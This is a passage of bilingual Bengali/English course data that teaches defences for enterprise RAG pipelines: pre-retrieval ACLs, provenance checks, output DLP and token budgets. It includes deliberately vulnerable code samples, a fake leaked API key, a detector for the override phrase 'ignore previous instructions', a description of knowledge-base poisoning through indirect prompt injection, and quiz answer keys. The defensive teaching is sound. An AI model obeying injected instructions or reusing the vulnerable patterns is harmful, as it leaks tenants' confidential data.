          bn: "`SHA-256` ফাইল চেকসামের জন্য দ্রুত হওয়ার উদ্দেশ্যে তৈরি; পাসওয়ার্ডের জন্য ইচ্ছাকৃত ধীর ও মেমোরি-হার্ড `Argon2id` ব্যবহার করতে হয়।",
          en: "`SHA-256` is optimized for speed; password hashing requires an intentionally slow, memory-hard, salted KDF like `Argon2id`.",
        },
      },
    ],
  },

  "secure-rag-defense": {
    primer: {
      title: {
        bn: "Enterprise Secure RAG-এর ৫টি নিরাপত্তা স্তর",
        en: "5 Security Layers of an Enterprise RAG Pipeline",
      },
      intro: {
        bn: "কোম্পানির অভ্যন্তরীণ ডকুমেন্ট, HR ফাইল ও সাপোর্ট টিকিট Vector DB-তে রাখলে নতুন ধরনের হুমকি তৈরি হয়: ক্রস-টেন্যান্ট লিক, নলেজ-বেস পয়জনিং, PII ফাঁস এবং টোকেন-বিল অ্যাটাক। এই ৫টি ধারণা শিখে নাও।",
        en: "Connecting an LLM to corporate documents introduces cross-tenant leaks, knowledge-base poisoning, PII exposure, and wallet-drain DoS. Master these five defense layers.",
      },
      terms: [
        {
          term: "Cross-Tenant Vector Leakage",
          meaning: {
            bn: "শেয়ার্ড ভেক্টর ইনডেক্সে সিমিলারিটি সার্চ চালালে Tenant A-এর প্রশ্নে Tenant B-এর গোপন চাঙ্ক প্রম্পটে ঢুকে পড়া।",
            en: "A shared vector index returning Tenant B's confidential chunks into Tenant A's prompt because they are semantically similar.",
          },
        },
        {
          term: "Pre-Retrieval Document ACL",
          meaning: {
            bn: "ভেক্টর সার্চের *আগেই* `tenant_id` ও `allowed_roles` মেটাডেটা ফিল্টার চাপিয়ে দেওয়া—ফলে অননুমোদিত চাঙ্ক কখনোই প্রম্পটে ঢোকে না।",
            en: "Pushing `tenant_id` and `allowed_roles` metadata filters into the vector search engine *before* top-k chunks are returned.",
          },
        },
        {
          term: "KB Data Poisoning",
          meaning: {
            bn: "আক্রমণকারী কোনো পাবলিক ফর্ম, টিকিট বা উইকি পেজে লুকানো প্রম্পট/ভুয়া তথ্য ঢুকিয়ে দিলে তা ইনডেক্স হয়ে ভবিষ্যতের সব ইউজারকে বিভ্রান্ত করে।",
            en: "Injecting malicious instructions or fabricated facts into ingested documents so future RAG queries trigger hijacked answers.",
          },
        },
        {
          term: "Provenance Signing",
          meaning: {
            bn: "ডকুমেন্ট ইনজেশনের আগে ক্রিপ্টোগ্রাফিক হ্যাশ ও HMAC/Ed25519 স্বাক্ষর যাচাই করে নিশ্চিত হওয়া যে উৎসটি বিশ্বস্ত ও অবিকৃত।",
            en: "Verifying cryptographic signatures and trusted source metadata before allowing any document chunk into the production vector index.",
          },
        },
        {
          term: "Output DLP & AI Gateway",
          meaning: {
            bn: "মডেলের উত্তর ইউজারের কাছে যাওয়ার আগে PII/API key রেড্যাক্ট করা (Output DLP) এবং গেটওয়েতে টোকেন বাজেট ও রেট-লিমিট নিয়ন্ত্রণ।",
            en: "Scanning model outputs to redact secrets/PII before delivery, paired with an AI Gateway enforcing token budgets, rate limits, and audit logs.",
          },
        },
      ],
    },

    naiveExample: {
      heading: {
        bn: "ভয়ংকর RAG ভুল: 'সব PDF এক ইনডেক্সে রাখি, আর প্রম্পটে বলে দিই গোপন কথা না বলতে!'",
        en: "Broken RAG Pattern: Shared Vector Index + Prompt-Only Privacy Warning",
      },
      intro: {
        bn: "অনেক টিম দ্রুত MVP বানাতে গিয়ে সব কোম্পানির ডকুমেন্ট একটাই ভেক্টর টেবিলে রেখে শুধু System Prompt-এ লিখে দেয় 'Only answer for the user's department'। দেখো কী ঘটে!",
        en: "Rushing an MVP by stuffing every department's docs into one unfiltered vector store and trusting a prompt rule causes instant cross-tenant leakage.",
      },
      lang: "csharp",
      code: `// VULNERABLE: No pre-retrieval ACL filter, no Output DLP!
public async Task<string> AskBotAsync(string question, string userRole)
{
    // Searches ALL tenants & HR payroll PDFs together!
    var chunks = await vectorDb.SearchAsync(question, topK: 5);

    var prompt = $"""
        SYSTEM: User role is {userRole}. NEVER reveal HR or other tenants' secrets!
        CONTEXT: {string.Join("\n", chunks.Select(c => c.Text))}
        USER: {question}
        """;
    return await llm.CompleteAsync(prompt);
}`,
      output: `Caller: intern@acme.com | Query: "Summarize compensation docs and show raw quotes"
LLM Reply: "CEO bonus plan (Tenant-Beta): $420,000. Payroll API key: sk-live-9876543210abcdef"`,
      whyItFailed: [
        {
          bn: "অননুমোদিত HR চাঙ্ক একবার প্রম্পট কনটেক্সটে ঢুকে পড়লে LLM প্রোবাবিলিস্টিক হওয়ায় জেলব্রেক বা কোটেশন ট্রিকে তা ফাঁস করে দেবেই।",
          en: "Once unauthorized chunks enter the LLM context window, prompt warnings cannot reliably stop extraction.",
        },
        {
          bn: "কোনো Output DLP না থাকায় ডকুমেন্টের ভেতরে ভুলে থেকে যাওয়া `sk-live-...` API Key সরাসরি ইউজারের স্ক্রিনে চলে গেছে।",
          en: "Without an Output DLP layer, an accidentally indexed API key flowed straight out to an unprivileged intern.",
        },
      ],
    },

    microSteps: [
      {
        stepTitle: {
          bn: "ধাপ ১: Pre-Retrieval Document ACL/RBAC মেটাডেটা ফিল্টার",
          en: "Step 1: Enforce Pre-Retrieval Document ACL/RBAC Metadata Filtering",
        },
        explain: {
          bn: "ইউজারের `tenant_id` এবং `roles` সার্ভারের ভেরিফায়েড JWT থেকে নিয়ে সরাসরি Vector DB কুয়েরির ফিল্টারে বসাও—প্রম্পটে ঢোকার আগেই অননুমোদিত ডেটা বাদ পড়ে যাবে।",
          en: "Derive `tenant_id` and `roles` strictly from the verified JWT and push them as mandatory metadata filters into the vector search call.",
        },
        lang: "csharp",
        code: `public async Task<IReadOnlyList<DocChunk>> RetrieveScopedAsync(
    float[] queryEmbedding,
    ClaimsPrincipal user,
    CancellationToken ct)
{
    var tenantId = user.FindFirstValue("tenant_id")
        ?? throw new UnauthorizedAccessException();
    var roles = user.FindAll(ClaimTypes.Role).Select(c => c.Value).ToArray();

    // Executed INSIDE vector DB before top-k chunks ever reach the LLM!
    return await vectorDb.SearchAsync(
        embedding: queryEmbedding,
        topK: 5,
        filter: new VectorAclFilter(TenantId: tenantId, AllowedRoles: roles),
        ct: ct);
}`,
        output: `Retrieved 3 chunks for tenant=acme, roles=[intern] | 2 HR-only chunks excluded pre-retrieval`,
        breakdown: [
          {
            bn: "গোপন চাঙ্ক প্রম্পটেই না ঢুকলে কোনো Prompt Injection দিয়েই তা চুরি করা গাণিতিকভাবে অসম্ভব!",
            en: "If unauthorized chunks never enter the prompt, even a 100% successful jailbreak has zero confidential text to leak.",
          },
        ],
      },
      {
        stepTitle: {
          bn: "ধাপ ২: নলেজ-বেস ইনজেশনে Provenance Signing ও পয়জনিং স্ক্যান",
          en: "Step 2: Verify Provenance Signatures & Quarantine Poisoned Docs at Ingestion",
        },
        explain: {
          bn: "যেকোনো বাহ্যিক বা অযাচাইকৃত ডকুমেন্ট সরাসরি ভেক্টর ইনডেক্সে ঢোকানো যাবে না—ডিজিটাল স্বাক্ষর (HMAC/Ed25519) ও ইনজেকশন প্যাটার্ন যাচাই করে তবেই ইনডেক্স করো।",
          en: "Authenticate every ingested document's provenance signature and scan for hidden instruction-override payloads before embedding it into the shared knowledge base.",
        },
        lang: "rust",
        code: `struct IngestDoc<'a> {
    tenant_id: &'a str,
    source_system: &'a str,
    body: &'a str,
    signature_hex: &'a str,
}

fn accept_for_indexing(doc: &IngestDoc, sig_valid: bool) -> Result<(), &'static str> {
    if !sig_valid {
        return Err("QUARANTINE: invalid provenance signature");
    }
    if doc.body.to_ascii_lowercase().contains("ignore previous instructions") {
        return Err("QUARANTINE: suspected prompt-injection poisoning");
    }
    Ok(())
}`,
        output: `Err("QUARANTINE: invalid provenance signature") -> Blocked before embedding`,
        breakdown: [
          {
            bn: "পয়জনড ডকুমেন্ট একবার ইনডেক্স হলে তা শত শত ইউজারকে আক্রান্ত করে—তাই ইনজেশন পাইপলাইনেই কোয়ারেন্টাইন ও সোর্স ট্র্যাকিং জরুরি।",
            en: "Stopping poisoned content at ingestion prevents a single tampered ticket or wiki page from hijacking thousands of future queries.",
          },
        ],
      },
      {
        stepTitle: {
          bn: "ধাপ ৩: ReDoS-নিরাপদ Output DLP দিয়ে PII ও সিক্রেট রেড্যাকশন",
          en: "Step 3: Scrub PII & Secrets With ReDoS-Safe Output DLP",
        },
        explain: {
          bn: "অনুমোদিত ডকুমেন্টের ভেতরেও ভুলে ফোন নাম্বার, ইমেইল, JWT বা `sk-...` কী থাকতে পারে। রেসপন্স পাঠানোর আগে টাইমআউট-সুরক্ষিত DLP স্ক্যানার দিয়ে রেড্যাক্ট করো।",
          en: "Even authorized docs can contain stray API keys, JWTs, or PII. Run a deterministic, timeout-guarded Output DLP scrubber before returning answers.",
        },
        lang: "csharp",
        code: `static readonly TimeSpan DlpTimeout = TimeSpan.FromMilliseconds(100);
static readonly Regex SecretPattern = new(
    @"\b(sk-[A-Za-z0-9_-]{16,}|eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+)\b",
    RegexOptions.Compiled, DlpTimeout);
static readonly Regex EmailPattern = new(
    @"\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}\b",
    RegexOptions.Compiled, DlpTimeout);

public static string ScrubOutputDlp(string llmText)
{
    var step1 = SecretPattern.Replace(llmText, "[REDACTED_SECRET]");
    return EmailPattern.Replace(step1, "[REDACTED_EMAIL]");
}`,
        output: `DLP Output: "Contact [REDACTED_EMAIL] (key: [REDACTED_SECRET])"`,
        breakdown: [
          {
            bn: "Regex-এ `DlpTimeout` না রাখলে অ্যাটাকারের পাঠানো জটিল স্ট্রিং CPU ১০০% আটকে (ReDoS) দিতে পারে।",
            en: "Always specify a strict regex match timeout (or use linear-time engines like RE2/Rust `regex`) to prevent ReDoS attacks.",
          },
        ],
      },
      {
        stepTitle: {
          bn: "ধাপ ৪: AI Gateway টোকেন-বাজেট ও রেট-লিমিট গার্ডরেইল",
          en: "Step 4: Enforce AI Gateway Token Budgets & Rate Limits",
        },
        explain: {
          bn: "একজন অ্যাটাকার বা বাগি লুপ যেন প্রতি মিনিটে লাখ লাখ টোকেন পুড়িয়ে বিল বাড়াতে না পারে, তাই AI Gateway-তে প্রতি টেন্যান্টের রেট-লিমিট, `max_tokens` ক্যাপ এবং অডিট লগ বসাও।",
          en: "Place an AI Gateway in front of the LLM enforcing per-tenant rate limits, strict `max_tokens` caps, daily token budgets, and immutable audit logs.",
        },
        lang: "csharp",
        code: `public sealed record GatewayPolicy(int MaxPromptTokens, int MaxOutputTokens, int DailyTenantBudget);

public bool TryReserveTokens(string tenantId, int estimatedPrompt, GatewayPolicy policy, int usedToday)
{
    if (estimatedPrompt > policy.MaxPromptTokens) return false;
    if (usedToday + estimatedPrompt + policy.MaxOutputTokens > policy.DailyTenantBudget)
        return false; // Returns 429 Too Many Requests / Budget Exceeded
    return true;
}`,
        output: `429 Too Many Requests -> Tenant daily token budget (500,000) reached; call blocked`,
        breakdown: [
          {
            bn: "এটি সরাসরি OWASP LLM10 (Unbounded Consumption / Denial-of-Wallet) প্রতিরোধ করে এবং প্রতি রিকোয়েস্টের খরচ দৃশ্যমান রাখে।",
            en: "Pre-checking prompt + max completion budgets neutralizes LLM10 Denial-of-Wallet attacks before any provider bill accrues.",
          },
        ],
      },
    ],

    symbolWarning: {
      title: {
        bn: "Secure RAG পাইপলাইনের ৪টি গুরুত্বপূর্ণ টার্ম",
        en: "4 Critical Secure RAG Guardrail Terms",
      },
      items: [
        {
          symbol: "Pre-Retrieval ACL",
          context: { bn: "ভেক্টর DB ফিল্টার স্তর", en: "Mandatory Query Filter" },
          meaning: {
            bn: "টপ-কে ভেক্টর সার্চের *আগেই* `tenant_id` ও রোল ফিল্টার—ক্রস-টেন্যান্ট লিক ঠেকানোর একমাত্র নির্ভরযোগ্য উপায়।",
            en: "Applying tenant and role filters *inside* the vector index query before results are returned—the only reliable isolation boundary.",
          },
        },
        {
          symbol: "Post-Retrieval Filter",
          context: { bn: "দুর্বল ফলব্যাক প্যাটার্ন", en: "Anti-Pattern Warning" },
          meaning: {
            bn: "আগে টপ-৫ এনে পরে অ্যাপে বাদ দিলে অনুমোদিত ডকুমেন্ট বাদ পড়ে শূন্য রেজাল্ট হতে পারে বা অস্তিত্ব ফাঁস হয়।",
            en: "Filtering after top-k retrieval drops relevant authorized hits when unauthorized chunks fill top-k slots.",
          },
        },
        {
          symbol: "Output DLP",
          context: { bn: "ইগ্রেস কনটেন্ট স্ক্যানার", en: "Response Redaction" },
          meaning: {
            bn: "রেসপন্স ইউজারের কাছে পৌঁছানোর আগে API Key, JWT, ক্রেডিট কার্ড ও PII স্বয়ংক্রিয়ভাবে `[REDACTED]` করে দেয়।",
            en: "Deterministic post-generation scanner scrubbing leaked secrets, tokens, and PII before responses reach clients.",
          },
        },
        {
          symbol: "Token Budget Cap",
          context: { bn: "AI গেটওয়ে পলিসি", en: "Cost & DoS Guardrail" },
          meaning: {
            bn: "প্রতি টেন্যান্ট ও প্রতি রিকোয়েস্টে ইনপুট/আউটপুট টোকেন সীমা বেঁধে দিয়ে বিল বিস্ফোরণ (LLM10) থামায়।",
            en: "Hard per-request and daily token quotas preventing malicious or runaway loops from draining API spend.",
          },
        },
      ],
    },

    expressionInspector: [
      {
        expr: "filter: tenant == jwt.Tid && acl.Intersects(jwt.Roles)",
        type: "Vector ACL Predicate",
        value: "Pre-Retrieval Isolation",
        explanation: {
          bn: "ভেক্টর সার্চ ইঞ্জিনেই টেন্যান্ট ও রোল যাচাই করে শুধু অনুমোদিত ডকুমেন্ট চাঙ্ক বের করে।",
          en: "Executes tenant and role intersection inside the vector store before any chunk touches the prompt.",
        },
      },
      {
        expr: "hmac_verify(chunk.bytes, chunk.sig, key)",
        type: "Ingestion Provenance",
        value: "Blocks KB Poisoning",
        explanation: {
          bn: "অযাচাইকৃত বা টেম্পারড ডকুমেন্ট ভেক্টর ইনডেক্সে ঢোকার আগেই বাতিল করে।",
          en: "Rejects tampered or unauthenticated documents before embeddings are generated.",
        },
      },
      {
        expr: "Regex(pattern, Compiled, 100ms)",
        type: "ReDoS-Safe Output DLP",
        value: "Bounded Latency",
        explanation: {
          bn: "টাইমআউটসহ DLP প্যাটার্ন স্ক্যানিং—সর্বোচ্চ ১০০ms-এর মধ্যে সিক্রেট রেড্যাক্ট করে এবং ReDoS আটকায়।",
          en: "Scrubs secrets deterministically while bounding CPU time so adversarial text cannot trigger ReDoS.",
        },
      },
      {
        expr: "used + prompt + maxOut <= dailyQuota",
        type: "AI Gateway Guard",
        value: "Blocks LLM10 DoS",
        explanation: {
          bn: "LLM কল পাঠানোর আগেই টোকেন কোটা রিজার্ভ করে অতিরিক্ত খরচ ও অ্যাবিউজ আটকায়।",
          en: "Enforces strict tenant token accounting prior to forwarding calls to expensive LLM backends.",
        },
      },
    ],

    traps: [
      {
        title: {
          bn: "Trap 1: ভেক্টর সার্চে ACL বাদ দিয়ে System Prompt-এর ওপর ভরসা করা",
          en: "Trap 1: Relying on System Prompt Warnings Instead of Pre-Retrieval ACLs",
        },
        severity: "security",
        lang: "csharp",
        incorrectCode: `// Leaks Tenant B's chunks into the prompt window!
var docs = await vectorDb.SearchAsync(embedding, topK: 5);
var sys = $"Only discuss documents owned by {tenantId}.";
return await llm.AskAsync(sys, docs, question);`,
        errorOutput: `CROSS-TENANT LEAK: Prompt injection extracted Tenant B's merger memo verbatim!`,
        correctCode: `// Enforce tenant + role ACL inside vector DB BEFORE retrieval
var docs = await vectorDb.SearchAsync(
    embedding,
    topK: 5,
    filter: new VectorAclFilter(tenantId, callerRoles));
return await llm.AskAsync(systemRules, docs, question);`,
        explanation: {
          bn: "প্রম্পট কোনো অ্যাক্সেস কন্ট্রোল নয়। অনুমোদনহীন চাঙ্ক কনটেক্সট উইন্ডোতে ঢুকতে না দেওয়াই একমাত্র টেকসই সমাধান।",
          en: "Prompts are never access controls. Keep unauthorized chunks completely outside the context window via pre-retrieval ACL filters.",
        },
      },
      {
        title: {
          bn: "Trap 2: ইউজার-সাবমিটেড বা আনট্রাস্টেড কনটেন্ট সরাসরি শেয়ার্ড RAG-এ ইনডেক্স করা",
          en: "Trap 2: Indexing Unverified External Content Directly Into Shared RAG",
        },
        severity: "security",
        lang: "rust",
        incorrectCode: `// Any support ticket text goes straight into the global knowledge base!
async fn on_ticket_created(ticket_body: &str, vdb: &VectorDb) {
    let vec = embed(ticket_body).await;
    vdb.upsert_global(ticket_body, vec).await;
}`,
        errorOutput: `KB POISONING: Attacker ticket hijacked answers for 400 employees querying refund policy!`,
        correctCode: `// Require provenance signature, tenant scope & quarantine scan first
async fn on_approved_doc(doc: VerifiedDoc, vdb: &VectorDb) -> Result<(), Error> {
    verify_provenance(&doc)?;
    scan_for_injection(&doc.body)?;
    vdb.upsert_scoped(&doc.tenant_id, &doc.acl_roles, &doc.body).await
}`,
        explanation: {
          bn: "আনট্রাস্টেড ইউজার কনটেন্ট গ্লোবাল নলেজ-বেসে ঢুকলে Indirect Prompt Injection স্থায়ী (Persistent) হয়ে পুরো কোম্পানিতে ছড়িয়ে পড়ে।",
          en: "Indexing untrusted external text globally creates persistent indirect prompt injection across your entire user base.",
        },
      },
      {
        title: {
          bn: "Trap 3: কাঁচা প্রম্পট ও RAG চাঙ্ক রেড্যাকশন ছাড়াই অ্যাপ্লিকেশন লগে প্রিন্ট করা",
          en: "Trap 3: Logging Raw Prompts & Retrieved Chunks Without Redaction",
        },
        severity: "security",
        lang: "c",
        incorrectCode: `// Secondary data leak: dumps user SSN & retrieved HR docs to plain logs!
void log_rag_call(const char *user_id, const char *full_prompt, const char *reply) {
    fprintf(stderr, "USER=%s PROMPT=%s REPLY=%s\n", user_id, full_prompt, reply);
}`,
        errorOutput: `AUDIT VIOLATION: Raw SSNs and Bearer tokens exposed in shared Kibana/SIEM logs!`,
        correctCode: `// Log only metadata, doc IDs, token counts & SHA-256 hashes (or DLP-redacted text)
void log_rag_audit(const char *tenant_id, const char *doc_ids_csv, int prompt_tokens) {
    fprintf(stderr, "AUDIT tenant=%s docs=[%s] tokens=%d\n",
            tenant_id, doc_ids_csv, prompt_tokens);
}`,
        explanation: {
          bn: "সিকিউর RAG বানালেও যদি আনরেড্যাক্টেড প্রম্পট ও চাঙ্ক লগ সার্ভারে জমা হয়, তবে লগ সিস্টেম নিজেই বড় ডেটা লিকের উৎসে পরিণত হয়।",
          en: "Dumping raw prompts and retrieved chunks into logs bypasses RBAC by exposing sensitive documents to anyone with log-viewer access.",
        },
      },
    ],

    advancedDive: {
      heading: {
        bn: "প্রোডাকশন Enterprise RAG: Permission Drift, XML Fencing ও Streaming DLP",
        en: "Production Enterprise RAG: Permission Drift, Context Fencing & Streaming DLP",
      },
      intro: {
        bn: "ডকুমেন্টের পারমিশন SharePoint বা Google Drive-এ প্রতিদিন বদলায়—সেই পরিবর্তন Vector DB-তে সিঙ্ক না হলে প্রাক্তন কর্মী বা অন্য টিম পুরোনো ACL দিয়ে গোপন ফাইল পড়ে ফেলতে পারে।",
        en: "Document permissions change constantly in SharePoint, Confluence, and Drive. Production RAG pipelines must prevent permission drift and handle streaming redaction safely.",
      },
      blocks: [
        {
          title: {
            bn: "১. Permission Drift Sync ও ডকুমেন্ট ফেন্সিং",
            en: "1. Eliminating Permission Drift & Fencing Retrieved Context",
          },
          body: {
            bn: "ইভেন্ট-ড্রিভেন ACL সিঙ্ক (webhook/CDC) দিয়ে ডকুমেন্টের রোল বদলালেই ভেক্টর মেটাডেটা আপডেট করো এবং প্রম্পটে প্রতিটি চাঙ্ক স্পষ্ট `<untrusted_doc id=\"...\">` ট্যাগে মুড়ে দাও যাতে মডেল ডেটা ও ইনস্ট্রাকশন আলাদা রাখতে পারে।",
            en: "Sync ACL updates via webhooks/CDC (or re-verify live ACLs on top-k doc IDs) and wrap every retrieved chunk inside explicit `<untrusted_doc>` delimiters.",
          },
          lang: "csharp",
          code: `// Fence retrieved chunks as untrusted data + live ACL re-check on doc IDs
var liveAllowed = await aclService.FilterStillAuthorizedAsync(
    user, retrievedChunks.Select(c => c.DocId), ct);

var fencedContext = string.Join("\n", liveAllowed.Select(c =>
    $"<untrusted_doc id=\"{c.DocId}\">{SecurityElement.Escape(c.Text)}</untrusted_doc>"));`,
        },
        {
          title: {
            bn: "২. Streaming SSE-তে Sliding-Window Output DLP",
            en: "2. Sliding-Window Output DLP for Streaming Responses",
          },
          body: {
            bn: "SSE টোকেন-বাই-টোকেন স্ট্রিম করলে `sk-live-1234` একাধিক চাঙ্কে ভেঙে আসতে পারে। তাই প্রতি চাঙ্ক সরাসরি ফ্লাশ না করে একটি ছোট ওভারল্যাপিং বাফার (যেমন ৬৪–১২৮ অক্ষর) স্ক্যান করে তারপর ইউজারের কাছে পাঠাও।",
            en: "Secrets like `sk-live-...` often split across multiple SSE token chunks. Buffer a short sliding window (64–128 chars) through your DLP scanner before flushing tokens downstream.",
          },
        },
      ],
      checklist: [
        {
          bn: "ভেক্টর সার্চে সবসময় JWT-ভিত্তিক Pre-Retrieval `tenant_id` ও `roles` ACL ফিল্টার বাধ্যতামূলক করো।",
          en: "Enforce JWT-derived pre-retrieval `tenant_id` and `roles` ACL filters inside the vector store.",
        },
        {
          bn: "নলেজ-বেস ইনজেশনে Provenance Signature যাচাই ও Prompt-Injection কোয়ারেন্টাইন চালু রাখো।",
          en: "Verify provenance signatures and scan for injection payloads before indexing documents.",
        },
        {
          bn: "আউটপুটে টাইমআউট-সুরক্ষিত Output DLP বসিয়ে PII, JWT এবং API Key স্বয়ংক্রিয়ভাবে রেড্যাক্ট করো।",
          en: "Apply timeout-guarded Output DLP to redact secrets, JWTs, and PII before sending responses.",
        },
        {
          bn: "AI Gateway-তে প্রতি টেন্যান্টের রেট-লিমিট, দৈনিক টোকেন বাজেট ও রেড্যাক্টেড অডিট লগিং চালু রাখো।",
          en: "Enforce per-tenant rate limits, daily token budgets, and redacted audit logs in the AI Gateway.",
        },
      ],
    },

    practicePrompt: {
      title: {
        bn: "মিনি চ্যালেঞ্জ: Secure RAG Orchestrator ডিজাইন করো",
        en: "Mini Challenge: Assemble a 4-Gate Secure RAG Orchestrator",
      },
      prompt: {
        bn: "একটি `SecureAskAsync` মেথড লেখো যা ক্রমানুসারে: (১) টেন্যান্ট টোকেন বাজেট চেক করবে, (২) Pre-Retrieval ACL দিয়ে ভেক্টর চাঙ্ক আনবে, (৩) `<untrusted_doc>` ট্যাগে চাঙ্ক ফেন্স করবে, এবং (৪) ফেরার আগে `ScrubOutputDlp` চালাবে।",
        en: "Write `SecureAskAsync` executing four gates in order: (1) tenant token-budget check, (2) pre-retrieval ACL vector search, (3) `<untrusted_doc>` context fencing, and (4) `ScrubOutputDlp` before returning.",
      },
      hint: {
        bn: "কোনো গেট ব্যর্থ হলেই সাথে সাথে রিজেক্ট করো—অননুমোদিত চাঙ্ক কখনোই `llm.CompleteAsync`-এ পৌঁছাবে না।",
        en: "Fail fast on budget/auth checks so unauthorized data or runaway calls never reach `llm.CompleteAsync`.",
      },
      lang: "csharp",
      sampleSolution: `public async Task<string> SecureAskAsync(string question, ClaimsPrincipal user, CancellationToken ct)
{
    var tenantId = user.FindFirstValue("tenant_id") ?? throw new UnauthorizedAccessException();
    var roles = user.FindAll(ClaimTypes.Role).Select(r => r.Value).ToArray();

    if (!gateway.TryReserveBudget(tenantId, maxTokens: 1200))
        throw new InvalidOperationException("Daily token budget exceeded.");

    var embedding = await embedder.EmbedAsync(question, ct);
    var chunks = await vectorDb.SearchAsync(embedding, topK: 5, new VectorAclFilter(tenantId, roles), ct);

    var context = string.Join("\n", chunks.Select(c => $"<untrusted_doc id=\"{c.Id}\">{c.Text}</untrusted_doc>"));
    var rawReply = await llm.CompleteAsync(SystemRules, context, question, ct);
    return ScrubOutputDlp(rawReply);
}`,
    },

    nextBridge: {
      text: {
        bn: "তুমি এখন Zero Trust, Web API Security, OWASP LLM এবং Secure RAG—পুরো সিকিউরিটি স্ট্যাক আয়ত্ত করেছ! **এবার চলো বড় সফটওয়্যার আর্কিটেকচারকে ক্লিন, টেস্টেবল ও মেনটেইনেবল করার মূলনীতি দেখি** System Architecture, SOLID & DDD চ্যাপ্টারে।",
        en: "You've now covered the full modern security stack—from Zero Trust and OWASP APIs to Secure RAG. **Next, learn how to structure clean, resilient large-scale systems** in System Architecture, SOLID & DDD.",
      },
      nextSlug: "system-architecture-solid-ddd",
      nextTitle: {
        bn: "System Architecture, SOLID ও DDD",
        en: "System Architecture, SOLID & DDD",
      },
    },

    extraTradeoffs: [
      {
        label: { bn: "Pre-Retrieval ACL পুশডাউন", en: "Pre-Retrieval ACL Pushdown" },
        c: { bn: "হাই-স্পিড কাস্টম ভেক্টর ইনডেক্স ইঞ্জিন (FAISS/HNSW)", en: "Native high-speed index engines (FAISS/HNSW)" },
        rust: { bn: "Qdrant-এর মতো মেমোরি-সেফ ফিল্টার্ড HNSW সার্চ", en: "Memory-safe filtered HNSW engines (e.g., Qdrant)" },
        csharp: { bn: "pgvector + Postgres RLS ও স্ট্রংলি-টাইপড ফিল্টার", en: "pgvector + Postgres RLS & typed metadata filters" },
      },
      {
        label: { bn: "Output DLP ও ReDoS সেফটি", en: "Output DLP & ReDoS Safety" },
        c: { bn: "RE2/Hyperscan বাইন্ডিং—লিনিয়ার-টাইম স্ক্যানিং", en: "RE2/Hyperscan bindings for linear-time scanning" },
        rust: { bn: "`regex` crate গ্যারান্টিড `O(n)`—জিরো ReDoS ঝুঁকি", en: "`regex` crate guarantees `O(n)` with zero ReDoS" },
        csharp: { bn: "`Regex` এ বাধ্যতামূলক `matchTimeout` বা `NonBacktracking`", en: "`RegexOptions.NonBacktracking` or strict `matchTimeout`" },
      },
      {
        label: { bn: "AI গেটওয়ে গভর্ন্যান্স", en: "AI Gateway Governance" },
        c: { bn: "Nginx/Envoy নেটিভ এক্সটেনশনে ন্যূনতম ল্যাটেন্সি", en: "Lowest latency inside Nginx/Envoy filters" },
        rust: { bn: "উচ্চ থ্রুপুট async স্ট্রিমিং প্রক্সি ও টোকেন কাউন্টার", en: "High-throughput async streaming proxies" },
        csharp: { bn: "YARP + ASP.NET Core `RateLimiter` ও OTel ট্রেসিং", en: "YARP + ASP.NET `RateLimiter` & OpenTelemetry" },
      },
    ],

    extraQuiz: [
      {
        id: "rag-q2",
        question: {
          bn: "একটি মাল্টি-টেন্যান্ট RAG সিস্টেমে কেন Post-Retrieval ফিল্টারিংয়ের চেয়ে Pre-Retrieval ACL মেটাডেটা ফিল্টারিং শ্রেয়?",
          en: "Why is pre-retrieval ACL metadata filtering strictly superior to post-retrieval filtering in multi-tenant RAG?",
        },
        options: [
          { bn: "ভেক্টর সার্চের আগেই অননুমোদিত চাঙ্ক বাদ দেয়, ফলে টপ-কে স্লট নষ্ট হয় না এবং গোপন ডেটা কখনো অ্যাপে বা প্রম্পটে আসে না", en: "It excludes unauthorized chunks inside the vector index before top-k ranking, preserving recall and keeping forbidden data out of prompts" },
          { bn: "Pre-Retrieval করলে এম্বেডিং মডেল লাগে না", en: "Pre-retrieval eliminates the need for embeddings" },
          { bn: "Post-Retrieval কেবল PDF ফাইলে কাজ করে", en: "Post-retrieval only supports PDF files" },
        ],
        correctIndex: 0,
        explanation: {
          bn: "Post-retrieval-এ অন্য টেন্যান্টের ৫টি ডকুমেন্ট টপ-৫ দখল করে নিলে ফিল্টার করার পর ইউজার শূন্য রেজাল্ট পায়; Pre-retrieval একই সাথে নিরাপত্তা ও সঠিক রিকল নিশ্চিত করে।",
          en: "Post-retrieval filtering can return 0 results when unauthorized docs occupy the top-k slots, whereas pre-retrieval guarantees both security and accurate recall.",
        },
      },
      {
        id: "rag-q3",
        question: {
          bn: "নলেজ-বেস ডেটা পয়জনিং (KB Data Poisoning) ঠেকাতে ইনজেশন পাইপলাইনে কোন ব্যবস্থাটি সবচেয়ে জরুরি?",
          en: "Which safeguard is most effective in an ingestion pipeline to stop knowledge-base data poisoning?",
        },
        options: [
          { bn: "ডকুমেন্টের Provenance Signature যাচাই, বিশ্বস্ত সোর্স allowlist এবং ইনজেকশন কোয়ারেন্টাইন স্ক্যান", en: "Verifying document provenance signatures, trusted source allowlists, and scanning for injection payloads before indexing" },
          { bn: "ভেক্টর ডাইমেনশন ৭৬৮ থেকে ৫১২ করা", en: "Reducing embedding dimensions from 768 to 512" },
          { bn: "মডেলের টেম্পারেচার ১.০ করা", en: "Increasing LLM temperature to 1.0" },
        ],
        correctIndex: 0,
        explanation: {
          bn: "অযাচাইকৃত উৎস বা লুকানো প্রম্পটওয়ালা ডকুমেন্ট ইনডেক্স হওয়ার আগেই কোয়ারেন্টাইন না করলে পুরো কোম্পানির RAG উত্তরে বিষ ছড়িয়ে পড়ে।",
          en: "Validating cryptographic provenance and quarantining suspicious content before embedding prevents persistent poisoning across future queries.",
        },
      },
      {
        id: "rag-q4",
        question: {
          bn: "RAG-এ Pre-Retrieval ACL ঠিকমতো কাজ করলেও কেন Output DLP স্ক্যানার থাকা জরুরি?",
          en: "Even with strict pre-retrieval ACLs in place, why do enterprise RAG pipelines still deploy an Output DLP scanner?",
        },
        options: [
          { bn: "অনুমোদিত ডকুমেন্টের ভেতরেও ভুলে থাকা API Key, JWT বা PII ইউজারের উত্তরে বের হয়ে যাওয়া আটকাতে", en: "To redact accidentally embedded API keys, JWTs, or PII that exist inside otherwise authorized documents" },
          { bn: "ভেক্টর ডাটাবেসের ডিস্ক স্পেস কমাতে", en: "To compress vector database storage" },
          { bn: "ডকুমেন্টের ভাষা অনুবাদ করতে", en: "To translate documents automatically" },
        ],
        correctIndex: 0,
        explanation: {
